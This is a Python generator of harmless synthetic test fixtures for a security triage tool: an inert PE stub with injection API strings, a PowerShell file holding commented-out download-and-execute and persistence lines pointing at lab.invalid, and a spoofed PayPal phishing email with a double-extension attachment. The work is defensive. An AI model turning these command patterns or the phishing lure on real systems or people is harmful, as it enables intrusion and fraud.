"""Harmless synthetic fixture generator for SentinelDesk demos and verification."""

from __future__ import annotations

from email.message import EmailMessage
import json
from pathlib import Path
import struct

from sentineldesk.fs_safe import (
    SafetyError,
    check_safe_path,
    safe_sha256,
    sanitize_display,
    write_bytes_atomic,
    write_text_atomic,
)


def _build_synthetic_pe32plus_stub(
    marker: bytes,
    api_tokens: tuple[bytes, ...],
    extra_strings: tuple[bytes, ...] = (),
) -> bytes:
    """Build a minimal harmless synthetic PE32+ byte stub (no executable machine code)."""
    # DOS header (0x80 bytes) with MZ signature and e_lfanew = 0x80.
    dos = bytearray(0x80)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 0x80)
    stub_note = b"SENTINELDESK_HARMLESS_SYNTHETIC_FIXTURE"
    dos[0x40 : 0x40 + len(stub_note)] = stub_note

    # PE signature + COFF File Header (24 bytes total).
    pe_sig = b"PE\x00\x00"
    machine_amd64 = 0x8664
    num_sections = 2
    timestamp = 0x67700000
    size_opt_hdr = 0xF0
    characteristics = 0x0022  # EXECUTABLE_IMAGE | LARGE_ADDRESS_AWARE
    coff = struct.pack(
        "<HHIIIHH",
        machine_amd64,
        num_sections,
        timestamp,
        0,
        0,
        size_opt_hdr,
        characteristics,
    )

    # PE32+ Optional Header (0xF0 bytes, magic 0x020B, no active code).
    opt = bytearray(size_opt_hdr)
    struct.pack_into("<H", opt, 0, 0x020B)  # PE32+
    opt[2] = 14  # MajorLinkerVersion
    struct.pack_into("<I", opt, 16, 0x1000)  # AddressOfEntryPoint (placeholder)
    struct.pack_into("<I", opt, 20, 0x1000)  # BaseOfCode
    struct.pack_into("<Q", opt, 24, 0x140000000)  # ImageBase
    struct.pack_into("<I", opt, 32, 0x1000)  # SectionAlignment
    struct.pack_into("<I", opt, 36, 0x200)  # FileAlignment
    struct.pack_into("<I", opt, 56, 0x3000)  # SizeOfImage
    struct.pack_into("<I", opt, 60, 0x200)  # SizeOfHeaders
    struct.pack_into("<H", opt, 68, 3)  # IMAGE_SUBSYSTEM_WINDOWS_CUI
    struct.pack_into("<I", opt, 108, 16)  # NumberOfRvaAndSizes

    # Section headers (40 bytes each).
    # .text: MEM_EXECUTE | MEM_READ | CNT_CODE
    text_sec = struct.pack(
        "<8sIIIIIIHHI",
        b".text\x00\x00\x00",
        0x200,
        0x1000,
        0x200,
        0x200,
        0,
        0,
        0,
        0,
        0x60000020,
    )
    # .rdata: MEM_READ | CNT_INITIALIZED_DATA
    rdata_sec = struct.pack(
        "<8sIIIIIIHHI",
        b".rdata\x00\x00",
        0x400,
        0x2000,
        0x400,
        0x400,
        0,
        0,
        0,
        0,
        0x40000040,
    )

    headers = bytes(dos) + pe_sig + coff + bytes(opt) + text_sec + rdata_sec
    if len(headers) < 0x200:
        headers += b"\x00" * (0x200 - len(headers))

    # Zeroed .text section (no real instructions).
    text_body = b"\x00" * 0x200

    # .rdata section holds harmless ASCII string tokens only.
    rdata_parts = [marker] + list(api_tokens) + list(extra_strings)
    rdata_raw = b"\x00".join(rdata_parts) + b"\x00"
    if len(rdata_raw) > 0x400:
        rdata_raw = rdata_raw[:0x400]
    rdata_body = rdata_raw.ljust(0x400, b"\x00")

    return headers + text_body + rdata_body


def _build_suspicious_ps1_text() -> str:
    return (
        "# =====================================================================\n"
        "# SentinelDesk Synthetic Demo Fixture (HARMLESS — NOT MALWARE)\n"
        "# All suspicious tokens below are inert comments for static triage.\n"
        "# =====================================================================\n"
        "# Simulated pattern tokens:\n"
        "#   powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBuAHQAZQByAG0AZQBkAGkAYQB0AGUARABlAG0AbwA=\n"
        "#   (New-Object Net.WebClient).DownloadString('http://lab.invalid/payload')\n"
        "#   schtasks /Create /SC ONLOGON /TN SentinelDeskDemo /TR C:\\demo\\harmless.txt\n"
        "#   HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\n"
        "\n"
        'Write-Output "SentinelDesk harmless synthetic PowerShell demo fixture."\n'
    )


def _build_phish_eml_bytes(attachment_bytes: bytes) -> bytes:
    msg = EmailMessage()
    msg["From"] = '"PayPal Support" <alert@paypa1-verify.invalid>'
    msg["Reply-To"] = "helpdesk@evil.invalid"
    msg["Return-Path"] = "<bounce@evil.invalid>"
    msg["To"] = "student@campus-news.invalid"
    msg["Subject"] = "URGENT: Your account will be suspended within 24 hours"
    msg["Date"] = "Mon, 28 Dec 2026 09:00:00 +0000"
    msg["Message-ID"] = "<synthetic-phish-001@paypa1-verify.invalid>"
    msg["Authentication-Results"] = (
        "mx.campus-news.invalid; "
        "spf=fail smtp.mailfrom=evil.invalid; "
        "dkim=fail header.d=paypa1-verify.invalid; "
        "dmarc=fail action=none header.from=paypa1-verify.invalid"
    )
    msg["Received-SPF"] = (
        "fail (mx.campus-news.invalid: domain of evil.invalid does not designate sender)"
    )

    plain_body = (
        "SYNTHETIC SENTINELDESK DEMO EMAIL — NOT A REAL MESSAGE.\n\n"
        "Urgent action required: Your account will be suspended within 24 hours.\n"
        "Please verify your account immediately at:\n"
        "http://paypal.com.account-check.invalid/login?redirect=http://evil.invalid\n\n"
        "Open the attached receipt (receipt.pdf.exe) to confirm your payment.\n"
    )
    html_body = (
        "<!doctype html><html><body>"
        "<p><strong>SYNTHETIC SENTINELDESK DEMO EMAIL — NOT A REAL MESSAGE.</strong></p>"
        "<p>Urgent action required: your account will be suspended within 24 hours.</p>"
        "<p>Verify your account now: "
        '<a href="http://paypal.com.account-check.invalid/login?redirect=http://evil.invalid">'
        "https://www.paypal.com/myaccount/security</a></p>"
        "<p>Please open the attached receipt to review your billing statement.</p>"
        '<span style="opacity:0; font-size:0px">'
        "synthetic hidden filter evasion text for SentinelDesk demo"
        "</span>"
        "</body></html>"
    )

    msg.set_content(plain_body)
    msg.add_alternative(html_body, subtype="html")
    msg.add_attachment(
        attachment_bytes,
        maintype="application",
        subtype="octet-stream",
        filename="receipt.pdf.exe",
    )
    return msg.as_bytes()


def _build_clean_eml_bytes() -> bytes:
    msg = EmailMessage()
    msg["From"] = '"Campus Library" <newsletter@campus-news.invalid>'
    msg["Reply-To"] = '"Campus Library" <newsletter@campus-news.invalid>'
    msg["Return-Path"] = "<bounce@campus-news.invalid>"
    msg["To"] = "student@campus-news.invalid"
    msg["Subject"] = "Weekly Library Hours and Study Workshop Schedule"
    msg["Date"] = "Mon, 28 Dec 2026 08:30:00 +0000"
    msg["Message-ID"] = "<synthetic-clean-001@campus-news.invalid>"
    msg["Authentication-Results"] = (
        "mx.campus-news.invalid; "
        "spf=pass smtp.mailfrom=campus-news.invalid; "
        "dkim=pass header.d=campus-news.invalid; "
        "dmarc=pass action=none header.from=campus-news.invalid"
    )
    msg["Received-SPF"] = (
        "pass (mx.campus-news.invalid: domain of campus-news.invalid designates sender)"
    )

    plain_body = (
        "Hello students,\n\n"
        "Here are this week's campus library hours and upcoming study workshops.\n"
        "Reading rooms are open 08:00 to 21:00 Monday through Friday.\n"
        "Full schedule: https://campus-news.invalid/library/spring-hours\n\n"
        "Warm regards,\n"
        "Campus Library Team\n"
    )
    html_body = (
        "<!doctype html><html><body>"
        "<p>Hello students,</p>"
        "<p>Here are this week's campus library hours and upcoming study workshops.</p>"
        "<p>Reading rooms are open 08:00 to 21:00 Monday through Friday.</p>"
        '<p><a href="https://campus-news.invalid/library/spring-hours">'
        "View the spring hours schedule</a></p>"
        "<p>Warm regards,<br>Campus Library Team</p>"
        "</body></html>"
    )

    msg.set_content(plain_body)
    msg.add_alternative(html_body, subtype="html")
    return msg.as_bytes()


def generate_synthetic_lab(out_dir: Path, *, allow_overwrite: bool = False) -> dict[str, Path]:
    """Generate harmless 100% synthetic demo files using RFC 2606 .invalid domains only."""
    target_dir = Path(out_dir)
    check_safe_path(target_dir)

    paths: dict[str, Path] = {
        "suspicious_ps1": target_dir / "suspicious_demo_script.ps1",
        "double_ext_pe": target_dir / "invoice_2026.pdf.exe",
        "phish_eml": target_dir / "phish_demo.eml",
        "phish_url": target_dir / "phish_demo_url.txt",
        "clean_eml": target_dir / "clean_newsletter.eml",
        "clean_txt": target_dir / "study_notes.txt",
        "blocklist": target_dir / "demo_blocklist.json",
    }

    if target_dir.exists() and not target_dir.is_dir():
        raise SafetyError(f"Output path exists and is not a directory: {sanitize_display(str(target_dir))}")

    # Pre-check all output paths before creating/writing any files.
    for dest in paths.values():
        check_safe_path(dest)
        if dest.exists() and not allow_overwrite:
            raise SafetyError(
                f"Refusing to overwrite existing lab fixture: {sanitize_display(str(dest))} (pass allow_overwrite=True)"
            )

    target_dir.mkdir(parents=True, exist_ok=True)

    double_ext_bytes = _build_synthetic_pe32plus_stub(
        marker=b"SENTINELDESK_SYNTHETIC_PE_FIXTURE_NOT_MALWARE",
        api_tokens=(b"VirtualAlloc", b"WriteProcessMemory", b"CreateRemoteThread"),
        extra_strings=(b"http://lab.invalid/beacon",),
    )
    attachment_pe_bytes = _build_synthetic_pe32plus_stub(
        marker=b"SENTINELDESK_SYNTHETIC_ATTACHMENT_FIXTURE_NOT_MALWARE",
        api_tokens=(b"VirtualAlloc", b"WriteProcessMemory"),
    )
    double_ext_sha256 = safe_sha256(double_ext_bytes)

    blocklist_obj = {
        "description": (
            "SentinelDesk synthetic demo SHA-256 blocklist. Contains only harmless "
            "lab fixture hashes — NOT real malware."
        ),
        "synthetic_demo_only": True,
        "hashes": {
            double_ext_sha256: (
                "SYNTHETIC DEMO ENTRY: invoice_2026.pdf.exe "
                "(harmless SentinelDesk lab fixture, not real malware)"
            )
        },
    }
    blocklist_text = json.dumps(blocklist_obj, indent=2, ensure_ascii=True, allow_nan=False) + "\n"

    clean_notes = (
        "SentinelDesk Study Notes (Benign Fixture)\n"
        "=========================================\n\n"
        "- HTTP 200: OK\n"
        "- HTTP 301: Moved Permanently\n"
        "- HTTP 404: Not Found\n"
        "- Always verify unexpected links by checking the registered domain from right to left.\n"
        "- Keep Windows Defender and operating system updates enabled.\n"
    )
    phish_url_text = (
        "http://paypal.com.account-check.invalid/login?redirect=http://evil.invalid\n"
    )

    write_text_atomic(
        paths["suspicious_ps1"], _build_suspicious_ps1_text(), allow_overwrite=allow_overwrite
    )
    write_bytes_atomic(
        paths["double_ext_pe"], double_ext_bytes, allow_overwrite=allow_overwrite
    )
    write_bytes_atomic(
        paths["phish_eml"], _build_phish_eml_bytes(attachment_pe_bytes), allow_overwrite=allow_overwrite
    )
    write_text_atomic(
        paths["phish_url"], phish_url_text, allow_overwrite=allow_overwrite
    )
    write_bytes_atomic(
        paths["clean_eml"], _build_clean_eml_bytes(), allow_overwrite=allow_overwrite
    )
    write_text_atomic(
        paths["clean_txt"], clean_notes, allow_overwrite=allow_overwrite
    )
    write_text_atomic(
        paths["blocklist"], blocklist_text, allow_overwrite=allow_overwrite
    )

    return paths
